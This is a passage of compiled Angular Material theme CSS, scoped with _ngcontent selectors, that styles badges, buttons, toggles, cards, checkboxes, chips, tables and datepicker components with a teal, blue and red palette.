      text-overflow: ellipsis;
      pointer-events: none
    }

    .mat-badge-content.mat-badge-active[_ngcontent-ieb-c9] {
      -webkit-transform: none;
      transform: none
    }

    .mat-badge-small[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      width: 16px;
      height: 16px;
      line-height: 16px
    }

    .mat-badge-small.mat-badge-above[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      top: -8px
    }

    .mat-badge-small.mat-badge-below[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      bottom: -8px
    }

    .mat-badge-small.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: -16px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-small.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: auto;
      right: -16px
    }

    .mat-badge-small.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: -16px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-small.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: auto;
      left: -16px
    }

    .mat-badge-small.mat-badge-overlap.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: -8px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-small.mat-badge-overlap.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: auto;
      right: -8px
    }

    .mat-badge-small.mat-badge-overlap.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: -8px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-small.mat-badge-overlap.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: auto;
      left: -8px
    }

    .mat-badge-medium[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      width: 22px;
      height: 22px;
      line-height: 22px
    }

    .mat-badge-medium.mat-badge-above[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      top: -11px
    }

    .mat-badge-medium.mat-badge-below[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      bottom: -11px
    }

    .mat-badge-medium.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: -22px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-medium.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: auto;
      right: -22px
    }

    .mat-badge-medium.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: -22px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-medium.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: auto;
      left: -22px
    }

    .mat-badge-medium.mat-badge-overlap.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: -11px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-medium.mat-badge-overlap.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: auto;
      right: -11px
    }

    .mat-badge-medium.mat-badge-overlap.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: -11px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-medium.mat-badge-overlap.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: auto;
      left: -11px
    }

    .mat-badge-large[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      width: 28px;
      height: 28px;
      line-height: 28px
    }

    .mat-badge-large.mat-badge-above[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      top: -14px
    }

    .mat-badge-large.mat-badge-below[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      bottom: -14px
    }

    .mat-badge-large.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: -28px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-large.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: auto;
      right: -28px
    }

    .mat-badge-large.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: -28px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-large.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: auto;
      left: -28px
    }

    .mat-badge-large.mat-badge-overlap.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: -14px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-large.mat-badge-overlap.mat-badge-before[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      left: auto;
      right: -14px
    }

    .mat-badge-large.mat-badge-overlap.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: -14px
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-badge-large.mat-badge-overlap.mat-badge-after[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      right: auto;
      left: -14px
    }

    .mat-bottom-sheet-container[_ngcontent-ieb-c9] {
      box-shadow: 0 8px 10px -5px rgba(0, 0, 0, .2), 0 16px 24px 2px rgba(0, 0, 0, .14), 0 6px 30px 5px rgba(0, 0, 0, .12);
      background: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-button[_ngcontent-ieb-c9],
    .mat-icon-button[_ngcontent-ieb-c9],
    .mat-stroked-button[_ngcontent-ieb-c9] {
      color: inherit;
      background: 0 0
    }

    .mat-button.mat-primary[_ngcontent-ieb-c9],
    .mat-icon-button.mat-primary[_ngcontent-ieb-c9],
    .mat-stroked-button.mat-primary[_ngcontent-ieb-c9] {
      color: #009688
    }

    .mat-button.mat-accent[_ngcontent-ieb-c9],
    .mat-icon-button.mat-accent[_ngcontent-ieb-c9],
    .mat-stroked-button.mat-accent[_ngcontent-ieb-c9] {
      color: #2196f3
    }

    .mat-button.mat-warn[_ngcontent-ieb-c9],
    .mat-icon-button.mat-warn[_ngcontent-ieb-c9],
    .mat-stroked-button.mat-warn[_ngcontent-ieb-c9] {
      color: #f44336
    }

    .mat-button.mat-accent[disabled][_ngcontent-ieb-c9],
    .mat-button.mat-primary[disabled][_ngcontent-ieb-c9],
    .mat-button.mat-warn[disabled][_ngcontent-ieb-c9],
    .mat-button[disabled][disabled][_ngcontent-ieb-c9],
    .mat-icon-button.mat-accent[disabled][_ngcontent-ieb-c9],
    .mat-icon-button.mat-primary[disabled][_ngcontent-ieb-c9],
    .mat-icon-button.mat-warn[disabled][_ngcontent-ieb-c9],
    .mat-icon-button[disabled][disabled][_ngcontent-ieb-c9],
    .mat-stroked-button.mat-accent[disabled][_ngcontent-ieb-c9],
    .mat-stroked-button.mat-primary[disabled][_ngcontent-ieb-c9],
    .mat-stroked-button.mat-warn[disabled][_ngcontent-ieb-c9],
    .mat-stroked-button[disabled][disabled][_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .26)
    }

    .mat-button.mat-primary[_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9],
    .mat-icon-button.mat-primary[_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9],
    .mat-stroked-button.mat-primary[_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-button.mat-accent[_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9],
    .mat-icon-button.mat-accent[_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9],
    .mat-stroked-button.mat-accent[_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-button.mat-warn[_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9],
    .mat-icon-button.mat-warn[_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9],
    .mat-stroked-button.mat-warn[_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-button[disabled][_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9],
    .mat-icon-button[disabled][_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9],
    .mat-stroked-button[disabled][_ngcontent-ieb-c9] .mat-button-focus-overlay[_ngcontent-ieb-c9] {
      background-color: transparent
    }

    .mat-button[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-icon-button[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-stroked-button[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      opacity: .1;
      background-color: currentColor
    }

    .mat-button-focus-overlay[_ngcontent-ieb-c9] {
      background: #000
    }

    .mat-stroked-button[_ngcontent-ieb-c9]:not([disabled]) {
      border-color: rgba(0, 0, 0, .12)
    }

    .mat-fab[_ngcontent-ieb-c9],
    .mat-flat-button[_ngcontent-ieb-c9],
    .mat-mini-fab[_ngcontent-ieb-c9],
    .mat-raised-button[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87);
      background-color: #fff
    }

    .mat-fab.mat-accent[_ngcontent-ieb-c9],
    .mat-fab.mat-primary[_ngcontent-ieb-c9],
    .mat-fab.mat-warn[_ngcontent-ieb-c9],
    .mat-flat-button.mat-accent[_ngcontent-ieb-c9],
    .mat-flat-button.mat-primary[_ngcontent-ieb-c9],
    .mat-flat-button.mat-warn[_ngcontent-ieb-c9],
    .mat-mini-fab.mat-accent[_ngcontent-ieb-c9],
    .mat-mini-fab.mat-primary[_ngcontent-ieb-c9],
    .mat-mini-fab.mat-warn[_ngcontent-ieb-c9],
    .mat-raised-button.mat-accent[_ngcontent-ieb-c9],
    .mat-raised-button.mat-primary[_ngcontent-ieb-c9],
    .mat-raised-button.mat-warn[_ngcontent-ieb-c9] {
      color: #fff
    }

    .mat-fab.mat-accent[disabled][_ngcontent-ieb-c9],
    .mat-fab.mat-primary[disabled][_ngcontent-ieb-c9],
    .mat-fab.mat-warn[disabled][_ngcontent-ieb-c9],
    .mat-fab[disabled][disabled][_ngcontent-ieb-c9],
    .mat-flat-button.mat-accent[disabled][_ngcontent-ieb-c9],
    .mat-flat-button.mat-primary[disabled][_ngcontent-ieb-c9],
    .mat-flat-button.mat-warn[disabled][_ngcontent-ieb-c9],
    .mat-flat-button[disabled][disabled][_ngcontent-ieb-c9],
    .mat-mini-fab.mat-accent[disabled][_ngcontent-ieb-c9],
    .mat-mini-fab.mat-primary[disabled][_ngcontent-ieb-c9],
    .mat-mini-fab.mat-warn[disabled][_ngcontent-ieb-c9],
    .mat-mini-fab[disabled][disabled][_ngcontent-ieb-c9],
    .mat-raised-button.mat-accent[disabled][_ngcontent-ieb-c9],
    .mat-raised-button.mat-primary[disabled][_ngcontent-ieb-c9],
    .mat-raised-button.mat-warn[disabled][_ngcontent-ieb-c9],
    .mat-raised-button[disabled][disabled][_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .26);
      background-color: rgba(0, 0, 0, .12)
    }

    .mat-fab.mat-primary[_ngcontent-ieb-c9],
    .mat-flat-button.mat-primary[_ngcontent-ieb-c9],
    .mat-mini-fab.mat-primary[_ngcontent-ieb-c9],
    .mat-raised-button.mat-primary[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-fab.mat-accent[_ngcontent-ieb-c9],
    .mat-flat-button.mat-accent[_ngcontent-ieb-c9],
    .mat-mini-fab.mat-accent[_ngcontent-ieb-c9],
    .mat-raised-button.mat-accent[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-fab.mat-warn[_ngcontent-ieb-c9],
    .mat-flat-button.mat-warn[_ngcontent-ieb-c9],
    .mat-mini-fab.mat-warn[_ngcontent-ieb-c9],
    .mat-raised-button.mat-warn[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-fab.mat-accent[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-fab.mat-primary[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-fab.mat-warn[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-flat-button.mat-accent[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-flat-button.mat-primary[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-flat-button.mat-warn[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-mini-fab.mat-accent[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-mini-fab.mat-primary[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-mini-fab.mat-warn[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-raised-button.mat-accent[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-raised-button.mat-primary[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9],
    .mat-raised-button.mat-warn[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: rgba(255, 255, 255, .1)
    }

    .mat-flat-button[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]),
    .mat-stroked-button[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-raised-button[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 3px 1px -2px rgba(0, 0, 0, .2), 0 2px 2px 0 rgba(0, 0, 0, .14), 0 1px 5px 0 rgba(0, 0, 0, .12)
    }

    .mat-raised-button[_ngcontent-ieb-c9]:not([disabled]):active:not([class*=mat-elevation-z]) {
      box-shadow: 0 5px 5px -3px rgba(0, 0, 0, .2), 0 8px 10px 1px rgba(0, 0, 0, .14), 0 3px 14px 2px rgba(0, 0, 0, .12)
    }

    .mat-raised-button[disabled][_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-fab[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]),
    .mat-mini-fab[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 3px 5px -1px rgba(0, 0, 0, .2), 0 6px 10px 0 rgba(0, 0, 0, .14), 0 1px 18px 0 rgba(0, 0, 0, .12)
    }

    .mat-fab[_ngcontent-ieb-c9]:not([disabled]):active:not([class*=mat-elevation-z]),
    .mat-mini-fab[_ngcontent-ieb-c9]:not([disabled]):active:not([class*=mat-elevation-z]) {
      box-shadow: 0 7px 8px -4px rgba(0, 0, 0, .2), 0 12px 17px 2px rgba(0, 0, 0, .14), 0 5px 22px 4px rgba(0, 0, 0, .12)
    }

    .mat-fab[disabled][_ngcontent-ieb-c9]:not([class*=mat-elevation-z]),
    .mat-mini-fab[disabled][_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-button-toggle-group[_ngcontent-ieb-c9],
    .mat-button-toggle-standalone[_ngcontent-ieb-c9] {
      box-shadow: 0 3px 1px -2px rgba(0, 0, 0, .2), 0 2px 2px 0 rgba(0, 0, 0, .14), 0 1px 5px 0 rgba(0, 0, 0, .12)
    }

    .mat-button-toggle-group-appearance-standard[_ngcontent-ieb-c9],
    .mat-button-toggle-standalone.mat-button-toggle-appearance-standard[_ngcontent-ieb-c9] {
      box-shadow: none;
      border: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-button-toggle[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .38)
    }

    .mat-button-toggle[_ngcontent-ieb-c9] .mat-button-toggle-focus-overlay[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .12)
    }

    .mat-button-toggle-appearance-standard[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87);
      background: #fff
    }

    .mat-button-toggle-appearance-standard[_ngcontent-ieb-c9] .mat-button-toggle-focus-overlay[_ngcontent-ieb-c9] {
      background-color: #000
    }

    .mat-button-toggle-group-appearance-standard[_ngcontent-ieb-c9] .mat-button-toggle[_ngcontent-ieb-c9]+.mat-button-toggle[_ngcontent-ieb-c9] {
      border-left: 1px solid rgba(0, 0, 0, .12)
    }

    [dir=rtl][_ngcontent-ieb-c9] .mat-button-toggle-group-appearance-standard[_ngcontent-ieb-c9] .mat-button-toggle[_ngcontent-ieb-c9]+.mat-button-toggle[_ngcontent-ieb-c9] {
      border-left: none;
      border-right: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-button-toggle-group-appearance-standard.mat-button-toggle-vertical[_ngcontent-ieb-c9] .mat-button-toggle[_ngcontent-ieb-c9]+.mat-button-toggle[_ngcontent-ieb-c9] {
      border-left: none;
      border-right: none;
      border-top: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-button-toggle-checked[_ngcontent-ieb-c9] {
      background-color: #e0e0e0;
      color: rgba(0, 0, 0, .54)
    }

    .mat-button-toggle-checked.mat-button-toggle-appearance-standard[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87)
    }

    .mat-button-toggle-disabled[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .26);
      background-color: #eee
    }

    .mat-button-toggle-disabled.mat-button-toggle-appearance-standard[_ngcontent-ieb-c9] {
      background: #fff
    }

    .mat-button-toggle-disabled.mat-button-toggle-checked[_ngcontent-ieb-c9] {
      background-color: #bdbdbd
    }

    .mat-card[_ngcontent-ieb-c9] {
      background: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-card[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 2px 1px -1px rgba(0, 0, 0, .2), 0 1px 1px 0 rgba(0, 0, 0, .14), 0 1px 3px 0 rgba(0, 0, 0, .12)
    }

    .mat-card.mat-card-flat[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-card-subtitle[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    .mat-checkbox-frame[_ngcontent-ieb-c9] {
      border-color: rgba(0, 0, 0, .54)
    }

    .mat-checkbox-checkmark[_ngcontent-ieb-c9] {
      fill: #fafafa
    }

    .mat-checkbox-checkmark-path[_ngcontent-ieb-c9] {
      stroke: #fafafa !important
    }

    @media (-ms-high-contrast:black-on-white) {
      .mat-checkbox-checkmark-path[_ngcontent-ieb-c9] {
        stroke: #000 !important
      }
    }

    .mat-checkbox-mixedmark[_ngcontent-ieb-c9] {
      background-color: #fafafa
    }

    .mat-checkbox-checked.mat-primary[_ngcontent-ieb-c9] .mat-checkbox-background[_ngcontent-ieb-c9],
    .mat-checkbox-indeterminate.mat-primary[_ngcontent-ieb-c9] .mat-checkbox-background[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-checkbox-checked.mat-accent[_ngcontent-ieb-c9] .mat-checkbox-background[_ngcontent-ieb-c9],
    .mat-checkbox-indeterminate.mat-accent[_ngcontent-ieb-c9] .mat-checkbox-background[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-checkbox-checked.mat-warn[_ngcontent-ieb-c9] .mat-checkbox-background[_ngcontent-ieb-c9],
    .mat-checkbox-indeterminate.mat-warn[_ngcontent-ieb-c9] .mat-checkbox-background[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-checkbox-disabled.mat-checkbox-checked[_ngcontent-ieb-c9] .mat-checkbox-background[_ngcontent-ieb-c9],
    .mat-checkbox-disabled.mat-checkbox-indeterminate[_ngcontent-ieb-c9] .mat-checkbox-background[_ngcontent-ieb-c9] {
      background-color: #b0b0b0
    }

    .mat-checkbox-disabled[_ngcontent-ieb-c9]:not(.mat-checkbox-checked) .mat-checkbox-frame[_ngcontent-ieb-c9] {
      border-color: #b0b0b0
    }

    .mat-checkbox-disabled[_ngcontent-ieb-c9] .mat-checkbox-label[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    @media (-ms-high-contrast:active) {
      .mat-checkbox-background[_ngcontent-ieb-c9] {
        background: 0 0
      }
    }

    .mat-checkbox[_ngcontent-ieb-c9]:not(.mat-checkbox-disabled).mat-primary .mat-checkbox-ripple[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: #009688
    }

    .mat-checkbox[_ngcontent-ieb-c9]:not(.mat-checkbox-disabled).mat-accent .mat-checkbox-ripple[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: #2196f3
    }

    .mat-checkbox[_ngcontent-ieb-c9]:not(.mat-checkbox-disabled).mat-warn .mat-checkbox-ripple[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: #f44336
    }

    .mat-chip.mat-standard-chip[_ngcontent-ieb-c9] {
      background-color: #e0e0e0;
      color: rgba(0, 0, 0, .87)
    }

    .mat-chip.mat-standard-chip[_ngcontent-ieb-c9] .mat-chip-remove[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87);
      opacity: .4
    }

    .mat-chip.mat-standard-chip[_ngcontent-ieb-c9]:not(.mat-chip-disabled):active {
      box-shadow: 0 3px 3px -2px rgba(0, 0, 0, .2), 0 3px 4px 0 rgba(0, 0, 0, .14), 0 1px 8px 0 rgba(0, 0, 0, .12)
    }

    .mat-chip.mat-standard-chip[_ngcontent-ieb-c9]:not(.mat-chip-disabled) .mat-chip-remove[_ngcontent-ieb-c9]:hover {
      opacity: .54
    }

    .mat-chip.mat-standard-chip.mat-chip-disabled[_ngcontent-ieb-c9] {
      opacity: .4
    }

    .mat-chip.mat-standard-chip[_ngcontent-ieb-c9]::after {
      background: #000
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-primary[_ngcontent-ieb-c9] {
      background-color: #009688;
      color: #fff
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-primary[_ngcontent-ieb-c9] .mat-chip-remove[_ngcontent-ieb-c9] {
      color: #fff;
      opacity: .4
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-primary[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background: rgba(255, 255, 255, .1)
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-warn[_ngcontent-ieb-c9] {
      background-color: #f44336;
      color: #fff
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-warn[_ngcontent-ieb-c9] .mat-chip-remove[_ngcontent-ieb-c9] {
      color: #fff;
      opacity: .4
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-warn[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background: rgba(255, 255, 255, .1)
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-accent[_ngcontent-ieb-c9] {
      background-color: #2196f3;
      color: #fff
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-accent[_ngcontent-ieb-c9] .mat-chip-remove[_ngcontent-ieb-c9] {
      color: #fff;
      opacity: .4
    }

    .mat-chip.mat-standard-chip.mat-chip-selected.mat-accent[_ngcontent-ieb-c9] .mat-ripple-element[_ngcontent-ieb-c9] {
      background: rgba(255, 255, 255, .1)
    }

    .mat-table[_ngcontent-ieb-c9] {
      background: #fff
    }

    .mat-table[_ngcontent-ieb-c9] tbody[_ngcontent-ieb-c9],
    .mat-table[_ngcontent-ieb-c9] tfoot[_ngcontent-ieb-c9],
    .mat-table[_ngcontent-ieb-c9] thead[_ngcontent-ieb-c9],
    .mat-table-sticky[_ngcontent-ieb-c9],
    [mat-footer-row][_ngcontent-ieb-c9],
    [mat-header-row][_ngcontent-ieb-c9],
    [mat-row][_ngcontent-ieb-c9],
    mat-footer-row[_ngcontent-ieb-c9],
    mat-header-row[_ngcontent-ieb-c9],
    mat-row[_ngcontent-ieb-c9] {
      background: inherit
    }

    mat-footer-row[_ngcontent-ieb-c9],
    mat-header-row[_ngcontent-ieb-c9],
    mat-row[_ngcontent-ieb-c9],
    td.mat-cell[_ngcontent-ieb-c9],
    td.mat-footer-cell[_ngcontent-ieb-c9],
    th.mat-header-cell[_ngcontent-ieb-c9] {
      border-bottom-color: rgba(0, 0, 0, .12)
    }

    .mat-header-cell[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    .mat-cell[_ngcontent-ieb-c9],
    .mat-footer-cell[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87)
    }

    .mat-calendar-arrow[_ngcontent-ieb-c9] {
      border-top-color: rgba(0, 0, 0, .54)
    }

    .mat-datepicker-content[_ngcontent-ieb-c9] .mat-calendar-next-button[_ngcontent-ieb-c9],
    .mat-datepicker-content[_ngcontent-ieb-c9] .mat-calendar-previous-button[_ngcontent-ieb-c9],
    .mat-datepicker-toggle[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    .mat-calendar-table-header[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .38)
    }

    .mat-calendar-table-header-divider[_ngcontent-ieb-c9]::after {
      background: rgba(0, 0, 0, .12)
    }

    .mat-calendar-body-label[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    .mat-calendar-body-cell-content[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .87);
      border-color: transparent
    }

    .mat-calendar-body-disabled[_ngcontent-ieb-c9]>.mat-calendar-body-cell-content[_ngcontent-ieb-c9]:not(.mat-calendar-body-selected) {
      color: rgba(0, 0, 0, .38)
    }

    .cdk-keyboard-focused[_ngcontent-ieb-c9] .mat-calendar-body-active[_ngcontent-ieb-c9]>.mat-calendar-body-cell-content[_ngcontent-ieb-c9]:not(.mat-calendar-body-selected),
    .cdk-program-focused[_ngcontent-ieb-c9] .mat-calendar-body-active[_ngcontent-ieb-c9]>.mat-calendar-body-cell-content[_ngcontent-ieb-c9]:not(.mat-calendar-body-selected),
    .mat-calendar-body-cell[_ngcontent-ieb-c9]:not(.mat-calendar-body-disabled):hover>.mat-calendar-body-cell-content[_ngcontent-ieb-c9]:not(.mat-calendar-body-selected) {
      background-color: rgba(0, 0, 0, .04)
    }

    .mat-calendar-body-today[_ngcontent-ieb-c9]:not(.mat-calendar-body-selected) {
      border-color: rgba(0, 0, 0, .38)
    }

    .mat-calendar-body-disabled[_ngcontent-ieb-c9]>.mat-calendar-body-today[_ngcontent-ieb-c9]:not(.mat-calendar-body-selected) {
      border-color: rgba(0, 0, 0, .18)
    }

    .mat-calendar-body-selected[_ngcontent-ieb-c9] {
      background-color: #009688;
      color: #fff
    }

    .mat-calendar-body-disabled[_ngcontent-ieb-c9]>.mat-calendar-body-selected[_ngcontent-ieb-c9] {
      background-color: rgba(0, 150, 136, .4)
    }

    .mat-calendar-body-today.mat-calendar-body-selected[_ngcontent-ieb-c9] {
      box-shadow: inset 0 0 0 1px #fff
    }

    .mat-datepicker-content[_ngcontent-ieb-c9] {
      box-shadow: 0 2px 4px -1px rgba(0, 0, 0, .2), 0 4px 5px 0 rgba(0, 0, 0, .14), 0 1px 10px 0 rgba(0, 0, 0, .12);
      background-color: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-datepicker-content.mat-accent[_ngcontent-ieb-c9] .mat-calendar-body-selected[_ngcontent-ieb-c9] {
      background-color: #2196f3;
      color: #fff
    }

    .mat-datepicker-content.mat-accent[_ngcontent-ieb-c9] .mat-calendar-body-disabled[_ngcontent-ieb-c9]>.mat-calendar-body-selected[_ngcontent-ieb-c9] {
      background-color: rgba(33, 150, 243, .4)
    }

    .mat-datepicker-content.mat-accent[_ngcontent-ieb-c9] .mat-calendar-body-today.mat-calendar-body-selected[_ngcontent-ieb-c9] {
      box-shadow: inset 0 0 0 1px #fff
    }

    .mat-datepicker-content.mat-warn[_ngcontent-ieb-c9] .mat-calendar-body-selected[_ngcontent-ieb-c9] {
      background-color: #f44336;
      color: #fff
    }

    .mat-datepicker-content.mat-warn[_ngcontent-ieb-c9] .mat-calendar-body-disabled[_ngcontent-ieb-c9]>.mat-calendar-body-selected[_ngcontent-ieb-c9] {
      background-color: rgba(244, 67, 54, .4)
    }

    .mat-datepicker-content.mat-warn[_ngcontent-ieb-c9] .mat-calendar-body-today.mat-calendar-body-selected[_ngcontent-ieb-c9] {
      box-shadow: inset 0 0 0 1px #fff
    }

    .mat-datepicker-content-touch[_ngcontent-ieb-c9] {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

